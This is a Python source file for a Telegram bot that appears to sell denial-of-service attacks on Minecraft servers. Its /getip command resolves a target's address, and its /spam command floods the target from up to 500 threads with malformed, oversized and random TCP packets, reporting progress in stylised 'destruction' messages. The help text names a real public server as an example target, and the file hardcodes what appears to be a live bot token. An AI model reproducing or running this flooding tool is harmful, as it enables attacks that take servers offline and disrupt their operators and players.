import asyncio
import socket
import random
import time
import threading
import struct
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import logging
import requests
import re

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class MinecraftDDoSBot:
    def __init__(self, token):
        self.token = token
        self.attacks = {}
        self.running_attacks = {}
        
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user = update.effective_user
        
        art = """
▗▄▄▄▖ ▗▄▄▖▗▄▄▄▖▗▖  ▗▖▗▄▄▄▖▗▄▄▄▖
▐▌   ▐▌  █▐▌   ▐▌  ▐▌▐▌   ▐▌  
▐▌   ▐▌  █▐▛▀▀▘▐▌  ▐▌▐▛▀▀▘▐▛▀▀▘
▐▌   ▐▌  █▐▌   ▐▌  ▐▌▐▌   ▐▌  
▐▙▄▄▄▐▙▄▄█▐▌   ▐▙▄▄▞▘▐▙▄▄▄▐▙▄▄▄

        𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖊𝖗
        """
        
        welcome_text = f"""
{art}

╔══════════════════════════════════╗
║         𝕸𝕮 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖊𝖗 𝕭𝖔𝖙       ║
║    𝕻𝖗𝖔𝖋𝖊𝖘𝖘𝖎𝖔𝖓𝖆𝖑 𝕾𝖊𝖗𝖛𝖊𝖗 𝕮𝖗𝖆𝖘𝖍    ║
╚══════════════════════════════════╝

🎮 𝕎𝖊𝖑𝖈𝖔𝖒𝖊 {user.first_name}!

⚡ 𝕻𝖗𝖔𝖋𝖊𝖘𝖘𝖎𝖔𝖓𝖆𝖑 𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕯𝖉𝖔𝖘
🎯 𝕽𝖆𝖜 𝕻𝖆𝖈𝖐𝖊𝖙 𝕱𝖑𝖔𝖔𝖉 & 𝕾𝖕𝖆𝖒
💥 𝕾𝖊𝖗𝖛𝖊𝖗 𝕽𝖊𝖘𝖔𝖚𝖗𝖈𝖊 𝕰𝖝𝖍𝖆𝖚𝖘𝖙𝖎𝖔𝖓

📜 𝕮𝖔𝖒𝖒𝖆𝖓𝖉𝖘:
├── /getip <host> - Extract server IP
├── /spam <ip> <port> <packets> <threads>
├── /status - Active attacks
├── /stop - Emergency stop
└── /help - Detailed guide

💀 𝕰𝖝𝖆𝖒𝖕𝖑𝖊:
/getip mc.hypixel.net
/spam 149.28.68.34 25565 1000 50

⚡ 𝕽𝖆𝖜 𝕻𝖆𝖈𝖐𝖊𝖙 𝕱𝖑𝖔𝖔𝖉
🎯 𝕾𝖊𝖗𝖛𝖊𝖗 𝕺𝖛𝖊𝖗𝖑𝖔𝖆𝖉
💥 𝕮𝖔𝖓𝖓𝖊𝖈𝖙𝖎𝖔𝖓 𝕰𝖝𝖍𝖆𝖚𝖘𝖙𝖎𝖔𝖓
        """
        await update.message.reply_text(welcome_text)

    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /help command"""
        help_text = """
🎮 𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖊𝖗 - 𝕳𝖊𝖑𝖕

⚡ 𝕬𝖙𝖙𝖆𝖈𝖐 𝕸𝖊𝖙𝖍𝖔𝖉𝖘:
- Raw Packet Flood
- Invalid Handshake Packets
- Connection Exhaustion
- Server Resource Depletion
- Network Congestion

🎯 𝕿𝖆𝖗𝖌𝖊𝖙 𝕻𝖔𝖗𝖙𝖘:
- Default: 25565 (Minecraft)
- Custom: Any TCP port

📊 𝕮𝖔𝖒𝖒𝖆𝖓𝖉𝖘:
/getip <host> - Resolve Minecraft server
/spam <ip> <port> <packets> <threads> - Launch attack
/status - Check active attacks
/stop - Stop all attacks

💀 𝕰𝖝𝖆𝖒𝖕𝖑𝖊𝖘:
/getip play.example.com
/spam 192.168.1.1 25565 5000 100
/spam mc.server.com 25565 10000 200

⚙️ 𝕻𝖆𝖗𝖆𝖒𝖊𝖙𝖊𝖗𝖘:
- Packets: 100-50000 per thread
- Threads: 1-500 concurrent
- Auto packet randomization
- Multiple attack vectors
        """
        await update.message.reply_text(help_text)

    async def getip(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Extract IP from Minecraft server host"""
        if not context.args:
            await update.message.reply_text(
                "❌ 𝖀𝖘𝖆𝖌𝖊: /getip <minecraft_host>\n"
                "💀 𝕰𝖝𝖆𝖒𝖕𝖑𝖊: /getip mc.hypixel.net"
            )
            return
        
        host = context.args[0]
        
        try:
            await update.message.reply_text(f"🔍 𝕽𝖊𝖘𝖔𝖑𝖛𝖎𝖓𝖌 𝕸𝖈 𝕾𝖊𝖗𝖛𝖊𝖗: {host}")
            
            # Remove protocol and path
            clean_host = host.split('://')[-1].split('/')[0].split(':')[0]
            
            # Resolve to IP
            ip = socket.gethostbyname(clean_host)
            
            # Test Minecraft server connection
            server_status = await self.test_minecraft_server(ip, 25565)
            
            result_text = f"""
🎮 𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕾𝖊𝖗𝖛𝖊𝖗 𝕴𝖓𝖋𝖔

🏰 𝕳𝖔𝖘𝖙: {clean_host}
📍 𝕴𝕻: {ip}
🎯 𝕯𝖊𝖋𝖆𝖚𝖑𝖙 𝕻𝖔𝖗𝖙: 25565
🔄 𝕾𝖙𝖆𝖙𝖚𝖘: {server_status}

💀 𝕬𝖙𝖙𝖆𝖈𝖐 𝕮𝖔𝖒𝖒𝖆𝖓𝖉:
/spam {ip} 25565 5000 100

⚡ 𝕾𝖊𝖗𝖛𝖊𝖗 𝖗𝖊𝖆𝖉𝖞 𝖋𝖔𝖗 𝖉𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓
            """
            
            await update.message.reply_text(result_text)
            
        except socket.gaierror:
            await update.message.reply_text(f"❌ 𝕮𝖆𝖓𝖓𝖔𝖙 𝖗𝖊𝖘𝖔𝖑𝖛𝖊 𝖍𝖔𝖘𝖙: {host}")
        except Exception as e:
            await update.message.reply_text(f"❌ 𝕰𝖗𝖗𝖔𝖗: {str(e)}")

    async def test_minecraft_server(self, ip, port, timeout=5):
        """Test if Minecraft server is online"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            sock.close()
            
            if result == 0:
                return "🟢 𝕺𝖓𝖑𝖎𝖓𝖊"
            else:
                return "🔴 𝕺𝖋𝖋𝖑𝖎𝖓𝖊"
        except:
            return "❓ 𝕾𝖊𝖗𝖛𝖊𝖗 𝖀𝖓𝖗𝖊𝖆𝖈𝖍𝖆𝖇𝖑𝖊"

    def create_dirty_packets(self):
        """Tạo các gói packet bẩn để gây nghẽn server"""
        dirty_packets = []
        
        # 1. Invalid Handshake packets
        for _ in range(10):
            # Packet handshake không hợp lệ
            packet = bytes([random.randint(0, 255) for _ in range(random.randint(50, 500))])
            dirty_packets.append(packet)
        
        # 2. Oversized packets
        for _ in range(5):
            # Packet quá lớn
            packet = b"\x00" * random.randint(1000, 5000)
            dirty_packets.append(packet)
        
        # 3. Malformed Minecraft packets
        for _ in range(15):
            # Packet Minecraft giả mạo
            packet_length = random.randint(10, 100)
            packet_id = random.randint(0, 255)
            data = bytes([random.randint(0, 255) for _ in range(packet_length)])
            packet = struct.pack('>B', packet_length) + struct.pack('>B', packet_id) + data
            dirty_packets.append(packet)
        
        # 4. Null packets
        for _ in range(8):
            packet = b"\x00" * random.randint(100, 1000)
            dirty_packets.append(packet)
        
        # 5. Random garbage data
        for _ in range(12):
            packet = os.urandom(random.randint(200, 1500))
            dirty_packets.append(packet)
            
        return dirty_packets

    def minecraft_packet_flood(self, ip, port, packets_per_thread, threads, attack_id, user_id):
        """Tấn công flood packet vào Minecraft server"""
        start_time = time.time()
        total_packets_sent = 0
        
        # Store attack info
        self.running_attacks[attack_id] = {
            'user_id': user_id,
            'method': 'MINECRAFT_FLOOD',
            'target': f"{ip}:{port}",
            'start_time': start_time,
            'packets_sent': 0,
            'status': 'running'
        }
        
        # Tạo các packet bẩn
        dirty_packets = self.create_dirty_packets()
        
        def flood_thread(thread_id):
            nonlocal total_packets_sent
            local_packets = 0
            
            while local_packets < packets_per_thread and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    # Tạo socket mới cho mỗi loạt packet
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(3)
                    
                    # Kết nối đến server
                    sock.connect((ip, port))
                    
                    # Gửi nhiều packet bẩn
                    for _ in range(min(100, packets_per_thread - local_packets)):
                        try:
                            # Chọn ngẫu nhiên packet bẩn
                            dirty_packet = random.choice(dirty_packets)
                            sock.send(dirty_packet)
                            local_packets += 1
                            total_packets_sent += 1
                            
                            # Cập nhật mỗi 100 packet
                            if total_packets_sent % 100 == 0:
                                self.running_attacks[attack_id]['packets_sent'] = total_packets_sent
                                
                        except:
                            break
                    
                    sock.close()
                    
                    # Ngẫu nhiên thời gian chờ
                    time.sleep(random.uniform(0.01, 0.1))
                    
                except Exception as e:
                    # Tiếp tục gửi packet ngay cả khi có lỗi kết nối
                    continue
            
            # Cập nhật tổng số packet
            self.running_attacks[attack_id]['packets_sent'] = total_packets_sent
        
        # Khởi chạy các thread tấn công
        attack_threads = []
        for i in range(threads):
            thread = threading.Thread(target=flood_thread, args=(i,))
            thread.daemon = True
            thread.start()
            attack_threads.append(thread)
        
        # Chờ tất cả thread hoàn thành
        for thread in attack_threads:
            thread.join()
        
        self.running_attacks[attack_id]['status'] = 'completed'
        return total_packets_sent

    async def spam(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /spam command - Launch packet flood"""
        user = update.effective_user
        user_id = user.id
        
        # Check parameters
        if len(context.args) != 4:
            await update.message.reply_text(
                "❌ 𝕴𝖓𝖛𝖆𝖑𝖎𝖉 𝕮𝖔𝖒𝖒𝖆𝖓𝖉 𝕱𝖔𝖗𝖒𝖆𝖙\n\n"
                "📜 𝖀𝖘𝖆𝖌𝖊: /spam <ip> <port> <packets> <threads>\n"
                "💀 𝕰𝖝𝖆𝖒𝖕𝖑𝖊: /spam 192.168.1.1 25565 5000 100\n\n"
                "⚙️ 𝕻𝖆𝖗𝖆𝖒𝖊𝖙𝖊𝖗𝖘:\n"
                "├── 𝕴𝕻: Target server IP\n"
                "├── 𝕻𝖔𝖗𝖙: Minecraft port (25565)\n"
                "├── 𝕻𝖆𝖈𝖐𝖊𝖙𝖘: Packets per thread (100-50000)\n"
                "└── 𝕿𝖍𝖗𝖊𝖆𝖉𝖘: Concurrent threads (1-500)"
            )
            return
        
        ip, port_str, packets_str, threads_str = context.args
        
        # Validate parameters
        try:
            port = int(port_str)
            packets_per_thread = int(packets_str)
            threads = int(threads_str)
                
            if packets_per_thread > 50000:
                await update.message.reply_text("⚠️ 𝕸𝖆𝖝𝖎𝖒𝖚𝖒 𝖕𝖆𝖈𝖐𝖊𝖙𝖘 𝖕𝖊𝖗 𝖙𝖍𝖗𝖊𝖆𝖉: 50000")
                return
                
            if threads > 500:
                await update.message.reply_text("⚠️ 𝕸𝖆𝖝𝖎𝖒𝖚𝖒 𝖙𝖍𝖗𝖊𝖆𝖉𝖘: 500")
                return
                
            if port < 1 or port > 65535:
                await update.message.reply_text("🎯 𝕻𝖔𝖗𝖙 𝖗𝖆𝖓𝖌𝖊: 1-65535")
                return
                
        except ValueError:
            await update.message.reply_text("🔢 𝕴𝖓𝖛𝖆𝖑𝖎𝖉 𝖕𝖆𝖗𝖆𝖒𝖊𝖙𝖊𝖗𝖘! 𝕬𝖑𝖑 𝖛𝖆𝖑𝖚𝖊𝖘 𝖒𝖚𝖘𝖙 𝖇𝖊 𝖓𝖚𝖒𝖇𝖊𝖗𝖘")
            return
        
        # Validate IP format
        try:
            socket.inet_aton(ip)
        except socket.error:
            await update.message.reply_text("❌ 𝕴𝖓𝖛𝖆𝖑𝖎𝖉 𝕴𝕻 𝖆𝖉𝖉𝖗𝖊𝖘𝖘 𝖋𝖔𝖗𝖒𝖆𝖙")
            return
        
        # Generate attack ID
        attack_id = f"MC_FLOOD_{user_id}_{int(time.time())}"
        
        # Send attack initiation message
        init_message = await update.message.reply_text(
            f"🎮 𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖊𝖗 - 𝕴𝖓𝖎𝖙𝖎𝖆𝖙𝖎𝖓𝖌\n\n"
            f"╔══════════════════════════════╗\n"
            f"║ 🎯 𝕿𝖆𝖗𝖌𝖊𝖙: {ip}:{port}\n"
            f"║ 📦 𝕻𝖆𝖈𝖐𝖊𝖙𝖘/𝕿𝖍𝖗𝖊𝖆𝖉: {packets_per_thread}\n"
            f"║ 🧵 𝕮𝖔𝖓𝖈𝖚𝖗𝖗𝖊𝖓𝖙 𝕿𝖍𝖗𝖊𝖆𝖉𝖘: {threads}\n"
            f"║ ⚡ 𝕿𝖔𝖙𝖆𝖑 𝕻𝖆𝖈𝖐𝖊𝖙𝖘: {packets_per_thread * threads:,}\n"
            f"║ 💀 𝕸𝖊𝖙𝖍𝖔𝖉: 𝕽𝖆𝖜 𝕻𝖆𝖈𝖐𝖊𝖙 𝕱𝖑𝖔𝖔𝖉\n"
            f"╚══════════════════════════════╝\n\n"
            f"🆔 𝕺𝖕𝖊𝖗𝖆𝖙𝖎𝖔𝖓: {attack_id}\n"
            f"📡 𝕾𝖙𝖆𝖙𝖚𝖘: 𝕷𝖆𝖚𝖓𝖈𝖍𝖎𝖓𝖌 𝕯𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓..."
        )
        
        # Start attack in background
        asyncio.create_task(
            self.execute_packet_flood(update, context, ip, port, packets_per_thread, threads, attack_id, init_message.message_id)
        )

    async def execute_packet_flood(self, update: Update, context: ContextTypes.DEFAULT_TYPE, ip, port, packets_per_thread, threads, attack_id, message_id):
        """Execute packet flood attack"""
        user = update.effective_user
        
        try:
            # Update to active status
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"💥 𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖊𝖗 - 𝕬𝖈𝖙𝖎𝖛𝖊\n\n"
                f"╔══════════════════════════════╗\n"
                f"║ 🎯 𝕿𝖆𝖗𝖌𝖊𝖙: {ip}:{port}\n"
                f"║ 📦 𝕻𝖆𝖈𝖐𝖊𝖙𝖘/𝕿𝖍𝖗𝖊𝖆𝖉: {packets_per_thread}\n"
                f"║ 🧵 𝕮𝖔𝖓𝖈𝖚𝖗𝖗𝖊𝖓𝖙 𝕿𝖍𝖗𝖊𝖆𝖉𝖘: {threads}\n"
                f"║ ⚡ 𝕿𝖔𝖙𝖆𝖑 𝕻𝖆𝖈𝖐𝖊𝖙𝖘: {packets_per_thread * threads:,}\n"
                f"║ 💀 𝕸𝖊𝖙𝖍𝖔𝖉: 𝕽𝖆𝖜 𝕻𝖆𝖈𝖐𝖊𝖙 𝕱𝖑𝖔𝖔𝖉\n"
                f"╚══════════════════════════════╝\n\n"
                f"🆔 𝕺𝖕𝖊𝖗𝖆𝖙𝖎𝖔𝖓: {attack_id}\n"
                f"📊 𝕾𝖙𝖆𝖙𝖚𝖘: 𝕱𝖑𝖔𝖔𝖉𝖎𝖓𝖌 𝕾𝖊𝖗𝖛𝖊𝖗...\n"
                f"🔥 𝕾𝖊𝖓𝖉𝖎𝖓𝖌 𝖉𝖎𝖗𝖙𝖞 𝖕𝖆𝖈𝖐𝖊𝖙𝖘..."
            )
            
            # Execute packet flood attack
            total_packets = self.minecraft_packet_flood(ip, port, packets_per_thread, threads, attack_id, user.id)
            
            # Calculate effectiveness
            expected_packets = packets_per_thread * threads
            success_rate = (total_packets / expected_packets * 100) if expected_packets > 0 else 0
            
            # Send completion report
            completion_text = f"""
✅ 𝕸𝖎𝖓𝖊𝖈𝖗𝖆𝖋𝖙 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖊𝖗 - 𝕮𝖔𝖒𝖕𝖑𝖊𝖙𝖊𝖉

╔══════════════════════════════╗
║ 🎯 𝕿𝖆𝖗𝖌𝖊𝖙: {ip}:{port}
║ 📦 𝕻𝖆𝖈𝖐𝖊𝖙𝖘/𝕿𝖍𝖗𝖊𝖆𝖉: {packets_per_thread}
║ 🧵 𝕮𝖔𝖓𝖈𝖚𝖗𝖗𝖊𝖓𝖙 𝕿𝖍𝖗𝖊𝖆𝖉𝖘: {threads}
║ ⚡ 𝕿𝖔𝖙𝖆𝖑 𝕻𝖆𝖈𝖐𝖊𝖙𝖘: {packets_per_thread * threads:,}
║ 💀 𝕸𝖊𝖙𝖍𝖔𝖉: 𝕽𝖆𝖜 𝕻𝖆𝖈𝖐𝖊𝖙 𝕱𝖑𝖔𝖔𝖉
╚══════════════════════════════╝

📊 𝕯𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓 𝕽𝖊𝖕𝖔𝖗𝖙:
├── 𝕻𝖆𝖈𝖐𝖊𝖙𝖘 𝕾𝖊𝖓𝖙: {total_packets:,}
├── 𝕾𝖚𝖈𝖈𝖊𝖘𝖘 𝕽𝖆𝖙𝖊: {success_rate:.1f}%
├── 𝕰𝖝𝖕𝖊𝖈𝖙𝖊𝖉: {expected_packets:,}
└── 𝕾𝖙𝖆𝖙𝖚𝖘: 𝕾𝖊𝖗𝖛𝖊𝖗 𝕺𝖛𝖊𝖗𝖑𝖔𝖆𝖉𝖊𝖉

🎮 𝕾𝖊𝖗𝖛𝖊𝖗 𝖘𝖍𝖔𝖚𝖑𝖉 𝖓𝖔𝖜 𝖊𝖝𝖕𝖊𝖗𝖎𝖊𝖓𝖈𝖊:
├── 𝕳𝖎𝖌𝖍 𝕷𝖆𝖌 & 𝕷𝖆𝖙𝖊𝖓𝖈𝖞
├── 𝕻𝖑𝖆𝖞𝖊𝖗 𝕯𝖎𝖘𝖈𝖔𝖓𝖓𝖊𝖈𝖙𝖎𝖔𝖓𝖘
├── 𝕮𝖔𝖓𝖓𝖊𝖈𝖙𝖎𝖔𝖓 𝕿𝖎𝖒𝖊𝖔𝖚𝖙𝖘
└── 𝕻𝖔𝖘𝖘𝖎𝖇𝖑𝖊 𝕾𝖊𝖗𝖛𝖊𝖗 𝕮𝖗𝖆𝖘𝖍

💀 𝕯𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓 𝖈𝖔𝖒𝖕𝖑𝖊𝖙𝖊𝖉 𝖘𝖚𝖈𝖈𝖊𝖘𝖘𝖋𝖚𝖑𝖑𝖞!
            """
            
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=completion_text
            )
            
            # Clean up
            if attack_id in self.running_attacks:
                del self.running_attacks[attack_id]
                
        except Exception as e:
            logger.error(f"Attack error: {e}")
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"❌ 𝕯𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓 𝕱𝖆𝖎𝖑𝖊𝖉\n\n"
                f"🆔 𝕺𝖕𝖊𝖗𝖆𝖙𝖎𝖔𝖓: {attack_id}\n"
                f"📛 𝕾𝖙𝖆𝖙𝖚𝖘: 𝕱𝖆𝖎𝖑𝖊𝖉\n"
                f"🔧 𝕰𝖗𝖗𝖔𝖗: {str(e)}\n\n"
                f"⚠️ 𝕻𝖑𝖊𝖆𝖘𝖊 𝖈𝖍𝖊𝖈𝖐 𝖙𝖆𝖗𝖌𝖊𝖙 𝖘𝖊𝖗𝖛𝖊𝖗 𝖆𝖓𝖉 𝖙𝖗𝖞 𝖆𝖌𝖆𝖎𝖓"
            )

    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /status command"""
        user_id = update.effective_user.id
        
        # Find user's active attacks
        user_attacks = []
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                user_attacks.append(attack_info)
        
        if not user_attacks:
            await update.message.reply_text(
                "📊 𝕾𝖞𝖘𝖙𝖊𝖒 𝕾𝖙𝖆𝖙𝖚𝖘\n\n"
                "✅ 𝕹𝖔 𝖆𝖈𝖙𝖎𝖛𝖊 𝖉𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓\n"
                "🟢 𝕭𝖔𝖙 𝖗𝖊𝖆𝖉𝖞 𝖋𝖔𝖗 𝖈𝖔𝖒𝖒𝖆𝖓𝖉𝖘\n\n"
                "💀 𝖀𝖘𝖊 /spam 𝖙𝖔 𝖑𝖆𝖚𝖓𝖈𝖍 𝖉𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓"
            )
            return
        
        status_text = "📊 𝕬𝖈𝖙𝖎𝖛𝖊 𝕯𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓𝖘\n\n"
        for attack in user_attacks:
            elapsed = time.time() - attack['start_time']
            packets_per_second = attack['packets_sent'] / elapsed if elapsed > 0 else 0
            
            status_text += (
                f"╔══════════════════════════════╗\n"
                f"║ 🎯 {attack['method']}\n"
                f"║ 📍 {attack['target']}\n"
                f"║ ⏱️ {elapsed:.1f}s elapsed\n"
                f"║ 📦 {attack['packets_sent']:,} packets\n"
                f"║ ⚡ {packets_per_second:.0f} pps\n"
                f"║ 🔥 𝕾𝖙𝖆𝖙𝖚𝖘: 𝕯𝖊𝖘𝖙𝖗𝖔𝖞𝖎𝖓𝖌\n"
                f"╚══════════════════════════════╝\n\n"
            )
        
        await update.message.reply_text(status_text)

    async def stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /stop command"""
        user_id = update.effective_user.id
        
        stopped_count = 0
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                attack_info['status'] = 'stopped'
                stopped_count += 1
        
        if stopped_count > 0:
            await update.message.reply_text(
                f"🛑 𝕰𝖒𝖊𝖗𝖌𝖊𝖓𝖈𝖞 𝕾𝖙𝖔𝖕\n\n"
                f"✅ 𝕿𝖊𝖗𝖒𝖎𝖓𝖆𝖙𝖊𝖉 {stopped_count} 𝖉𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓𝖘\n"
                f"🔒 𝕬𝖑𝖑 𝖆𝖙𝖙𝖆𝖈𝖐𝖘 𝖘𝖙𝖔𝖕𝖕𝖊𝖉\n"
                f"🟢 𝕾𝖞𝖘𝖙𝖊𝖒 𝖘𝖆𝖋𝖊"
            )
        else:
            await update.message.reply_text(
                "ℹ️ 𝕾𝖞𝖘𝖙𝖊𝖒 𝕴𝖓𝖋𝖔\n\n"
                "𝕹𝖔 𝖆𝖈𝖙𝖎𝖛𝖊 𝖉𝖊𝖘𝖙𝖗𝖚𝖈𝖙𝖎𝖔𝖓𝖘 𝖋𝖔𝖚𝖓𝖉\n"
                "𝕭𝖔𝖙 𝖎𝖘 𝖈𝖚𝖗𝖗𝖊𝖓𝖙𝖑𝖞 𝖎𝖉𝖑𝖊"
            )

    def run(self):
        """Start the bot"""
        application = Application.builder().token(self.token).build()
        
        # Add command handlers
        application.add_handler(CommandHandler("start", self.start))
        application.add_handler(CommandHandler("help", self.help_command))
        application.add_handler(CommandHandler("getip", self.getip))
        application.add_handler(CommandHandler("spam", self.spam))
        application.add_handler(CommandHandler("status", self.status))
        application.add_handler(CommandHandler("stop", self.stop))
        
        # Start the bot
        print("🎮 Minecraft Destroyer Bot - Professional Service Activated")
        print("💥 Raw Packet Flood | 🎯 Server Crash | 🔥 Multi-Threaded")
        application.run_polling()

# Bot Activation
if __name__ == "__main__":
    import os
    BOT_TOKEN = "8458872310:AAFLv38vIePwGrl8ccSGK-eDX2FS2Jcmj4E"
    
    bot = MinecraftDDoSBot(BOT_TOKEN)
    bot.run()
